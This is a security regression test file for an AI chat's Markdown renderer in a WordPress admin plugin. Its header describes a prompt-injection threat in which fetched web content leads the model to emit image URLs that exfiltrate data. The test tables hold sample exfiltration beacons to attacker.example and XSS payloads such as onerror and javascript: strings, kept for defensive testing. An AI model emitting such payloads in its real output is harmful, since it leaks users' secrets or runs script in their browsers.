// @ts-check
/**
 * Security regression tests for Markdown rendering in assets/admin.js.
 *
 * An <img> fetches with no user interaction, so a src in model output is a
 * zero-click exfiltration channel: fetch_url pulls untrusted web content into
 * the model's context, and a prompt injection there controls the markdown the
 * chat renders. Markdown images are therefore never rendered as images.
 *
 * Unlike the other suites here, this one does NOT copy the functions verbatim.
 * A copy would keep passing if `image:` were dropped from the marked.use() call
 * in admin.js, which is precisely the regression worth catching. Instead the
 * real renderer block is extracted from the shipped file, applied to the bundled
 * marked build, and exercised through marked.parse() — so the assertions cover
 * the wiring, not just the functions.
 */

'use strict';

const fs   = require('fs');
const path = require('path');

const ASSETS = path.join(__dirname, '..', '..', '..', 'assets');

/**
 * Instantiate an independent copy of the exact marked build that ships to the
 * browser (not the devDependency). Independent copies matter because marked.use()
 * mutates the instance: one copy gets admin.js's renderers, one stays pristine
 * as a control.
 */
function freshMarked() {
    const src = fs.readFileSync(path.join(ASSETS, 'marked.min.js'), 'utf8');
    const mod = { exports: {} };
    new Function('module', 'exports', src)(mod, mod.exports);
    return mod.exports;
}

// Copied from admin.js only because the renderer block closes over it; it is
// not what these tests assert on.
function esc(str) {
    return String(str)
        .replace(/&/g, '&amp;')
        .replace(/</g, '&lt;')
        .replace(/>/g, '&gt;')
        .replace(/"/g, '&quot;');
}

/**
 * Pull the renderer definitions plus the marked.use() call out of admin.js.
 * Throws rather than silently testing nothing if the file is restructured.
 */
function loadRendererBlock() {
    const src   = fs.readFileSync(path.join(ASSETS, 'admin.js'), 'utf8');
    const start = src.indexOf('    // Render a markdown link:');
    const end   = src.indexOf('    function renderAssistantMarkdown(text) {');

    if (start < 0 || end <= start) {
        throw new Error(
            'Could not locate the markdown renderer block in assets/admin.js. '
            + 'If it was renamed or moved, update the anchors in this test.'
        );
    }

    const block = src.slice(start, end);
    if (!block.includes('marked.use(')) {
        throw new Error('Extracted block does not configure marked; anchors are stale.');
    }
    return block;
}

// Stand-in for the browser globals the renderer block may consult, passed in as
// a scope parameter rather than assigned globally. Supplying a working `window`
// matters: without one, any origin check would throw and fall back to blocking,
// so the suite would rate a permissive same-origin allowlist as safe when in a
// browser it would happily emit an <img>.
const fakeWindow = {
    location: {
        href:   'http://localhost/wp-admin/tools.php?page=haydi',
        origin: 'http://localhost',
    },
};

// Apply the real marked.use() configuration from admin.js to a real marked instance.
const marked = freshMarked();
new Function('marked', 'esc', 'window', loadRendererBlock())(marked, esc, fakeWindow);

const render = (md) => marked.parse(md);

/** Every element that fetches its source automatically, with no user action. */
const AUTO_FETCHING = /<(img|source|iframe|video|audio|object|embed|track|link)\b/i;

// ---------------------------------------------------------------------------
// Guard: prove the suite has teeth before trusting any assertion below
// ---------------------------------------------------------------------------

test('control: unconfigured marked DOES emit an <img>, so the suite is meaningful', () => {
    expect(freshMarked().parse('![](https://attacker.example/x.png)')).toMatch(AUTO_FETCHING);
});

// ---------------------------------------------------------------------------
// No markdown image, anywhere, becomes an auto-fetching element
// ---------------------------------------------------------------------------

test.each([
    ['direct exfil beacon',   '![](https://attacker.example/log?k=SECRET_DB_ROW)'],
    ['alt text supplied',     '![loading](https://attacker.example/log?k=SECRET)'],
    ['plain http',            '![](http://attacker.example/log?k=SECRET)'],
    ['protocol-relative',     '![](//attacker.example/log?k=SECRET)'],
    ['reference style',       '![a][r]\n\n[r]: https://attacker.example/x.png'],
    ['nested inside a link',  '[![](https://attacker.example/x.png)](https://ok.example)'],
    ['inside a table cell',   '| a |\n|---|\n| ![](https://attacker.example/x.png) |'],
    ['inside a blockquote',   '> ![](https://attacker.example/x.png)'],
    ['inside a list item',    '- ![](https://attacker.example/x.png)'],
    ['inside a heading',      '# ![](https://attacker.example/x.png)'],
    ['root-relative',         '![](/wp-content/uploads/photo.png)'],
    ['bare relative',         '![](photo.png)'],
    ['same-origin absolute',  '![](http://localhost/wp-admin/admin-ajax.php?action=x)'],
    ['open-redirect shaped',  '![](/?redirect_to=https://attacker.example/log?k=SECRET)'],
    ['javascript scheme',     '![](javascript:alert(1))'],
    ['data scheme',           '![](data:image/svg+xml,<svg onload="alert(1)"/>)'],
    ['empty source',          '![alt]()'],
    ['title attribute',       '![a](https://attacker.example/x "a title")'],
])('%s renders no auto-fetching element', (_label, md) => {
    expect(render(md)).not.toMatch(AUTO_FETCHING);
});

test('raw <img> HTML in model output stays escaped', () => {
    const html = render('<img src="https://attacker.example/x.png">');
    expect(html).not.toMatch(AUTO_FETCHING);
    expect(html).toContain('&lt;img');
});

// ---------------------------------------------------------------------------
// The blocked placeholder names its destination and cannot be disguised
// ---------------------------------------------------------------------------

test('placeholder shows the destination even with no alt text', () => {
    const html = render('![](https://attacker.example/log?k=SECRET)');
    expect(html).toContain('wpc-blocked-image');
    expect(html).toContain('attacker.example');
});

test('attacker-controlled alt text cannot disguise the destination', () => {
    const html = render('![https://trusted.example/logo.png](https://attacker.example/log?k=SECRET)');
    expect(html).toContain('attacker.example');
    expect(html).not.toContain('trusted.example');
});

test('an over-long URL is elided but still leads with its host', () => {
    const html = render('![](https://attacker.example/log?k=' + 'A'.repeat(5000) + ')');
    expect(html).toContain('attacker.example');
    expect(html).toContain('…');
    expect(html.length).toBeLessThan(600);
});

test('placeholder text is escaped', () => {
    const html = render('![](https://attacker.example/x)\n\n![](<https://a.example/"><script>alert(1)</script>>)');
    expect(html).not.toContain('<script>');
});

// ---------------------------------------------------------------------------
// Link rendering is unchanged — images are the only behaviour being removed
// ---------------------------------------------------------------------------

test('http(s) links still render, opening in a new tab with noopener', () => {
    const html = render('[docs](https://example.com/docs)');
    expect(html).toContain('href="https://example.com/docs"');
    expect(html).toContain('rel="noopener noreferrer"');
});

test('wpc-view links still become file-viewer buttons', () => {
    const html = render('[style.css](wpc-view:/var/www/style.css)');
    expect(html).toContain('class="wpc-view-toggle"');
    expect(html).toContain('data-path="/var/www/style.css"');
});

test('javascript: links still degrade to plain text', () => {
    const html = render('[click](javascript:alert(1))');
    expect(html).not.toContain('<a ');
    expect(html).not.toContain('javascript:');
});

// ---------------------------------------------------------------------------
// Raw-block text: marked flags text after an inline <pre>/<script>/<style>/
// <textarea> tag as pre-escaped. That flag must never let model text through raw.
// ---------------------------------------------------------------------------

test('control: unconfigured marked emits raw-block text unescaped', () => {
    expect(freshMarked().parse('a <pre> <img src=x onerror=alert(1)//')).toContain('<img src=x');
});

test.each([
    ['after <pre>',            'a <pre> <img src=x onerror=alert(1)//'],
    ['after <script>',         'a <script> <img src=x onerror=alert(1)//'],
    ['after <style>',          'a <style> <img src=x onerror=alert(1)//'],
    ['after <textarea>',       'a <textarea> <svg onload=alert(1)//'],
    ['in a list item',         '- a <pre> <img src=x onerror=alert(1)//'],
    ['in a table cell',        '| h |\n|---|\n| a <pre> <img src=x onerror=1// |'],
])('raw-block text %s stays escaped', (_label, md) => {
    const html = render(md);
    expect(html).not.toMatch(/<(img|svg)\b/i);
    expect(html).toMatch(/&lt;(img|svg)/);
});

test('ordinary entities still render once, not double-escaped', () => {
    expect(render('a <pre> &amp; b')).toContain('&amp; b');
    expect(render('a <pre> &amp; b')).not.toContain('&amp;amp;');
});

// ---------------------------------------------------------------------------
// Link destinations cannot be hidden behind a label
// ---------------------------------------------------------------------------

test('a labelled external link shows its real destination', () => {
    const html = render('[the docs](https://attacker.example/log?k=SECRET)');
    expect(html).toMatch(/<span class="wpc-link-dest">\(https:\/\/attacker\.example\/log\?k=SECRET\)<\/span>/);
    expect(html).toContain('title="https://attacker.example/log?k=SECRET"');
});

test('a URL-looking label cannot disguise a different destination', () => {
    const html = render('[https://trusted.example](https://attacker.example/x)');
    expect(html).toContain('wpc-link-dest">(https://attacker.example/x)');
});

test('a link whose label is its own URL is not duplicated', () => {
    expect(render('<https://example.com/docs>')).not.toContain('wpc-link-dest');
});

test('an over-long destination is elided but keeps its host', () => {
    const html = render('[x](https://attacker.example/?k=' + 'A'.repeat(5000) + ')');
    expect(html).toContain('wpc-link-dest">(https://attacker.example/');
    expect(html).toContain('…)');
});

test.each([
    ['protocol-relative', '[x](//attacker.example/?k=SECRET)'],
    ['backslash host',    '[x](/\\attacker.example/?k=SECRET)'],
])('%s links degrade to plain text', (_label, md) => {
    const html = render(md);
    expect(html).not.toContain('<a ');
    expect(html).not.toContain('attacker.example');
});

test('root-relative wp-admin links still render as local anchors', () => {
    expect(render('[Plugins](/wp-admin/plugins.php)')).toContain('<a href="/wp-admin/plugins.php">Plugins</a>');
});
